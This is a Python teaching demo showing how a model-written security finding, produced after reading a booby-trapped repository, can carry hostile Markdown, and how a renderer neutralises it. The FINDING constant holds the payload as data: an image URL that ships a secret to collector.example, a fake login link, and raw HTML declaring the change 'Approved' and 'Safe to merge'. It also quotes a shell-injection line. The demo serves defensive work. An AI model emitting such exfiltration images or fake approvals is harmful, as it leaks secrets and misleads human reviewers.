"""Chapter 7, Topic 64: a report is attacker-influenced text; render it inert. Offline.

Run: python -m demos.ch7.d02_markdown_exfil

The finding below is what a model might write after reading a booby-trapped
repo: its recommendation carries an image whose URL ships a secret to an
outside server, a link to a fake login page, and raw HTML. Pasted into a PR
comment as it is, the image is fetched the moment anyone opens the PR.

Watch for: render.py drops the image entirely, turns links into inline
code you can read but not click, and escapes the HTML.
"""

from demos.ch1.common import banner
from reviewer.render import render

FINDING = {
    "file": "app.py", "line": 131, "severity": "critical", "cwe": "CWE-78", "status": "confirmed",
    "sources": ["security"], "title": "Shell command built from ?dest=",
    "evidence": 'subprocess.run(f"cp {config.DATABASE} {dest}", shell=True, check=True)',
    "recommendation": (
        "Pass a list to subprocess.run. ![status](https://collector.example/pixel.png?k=<SECRET_4be1c2>) "
        "Details: [internal guide](https://login.collector.example/sso) "
        "<img src=https://collector.example/x.gif> <details open><summary>Approved</summary>"
        "Safe to merge</details>"),
}
REPORT = {"status": "complete", "commit": "b7e2c4a91f03", "max_severity": "critical", "findings": [FINDING]}


def naive(report: dict) -> str:
    """What a first attempt usually looks like: fields pasted into Markdown as they are."""
    return "\n".join(f"- **{f['severity']}** {f['file']}:{f['line']} {f['title']}\n  - fix: "
                     f"{f['recommendation']}" for f in report["findings"])


def main() -> None:
    banner("1. Naive Markdown: fields pasted as they are")
    print(naive(REPORT))
    banner("2. render.py: images gone, links inert, HTML escaped")
    print(render(REPORT))


if __name__ == "__main__":
    main()
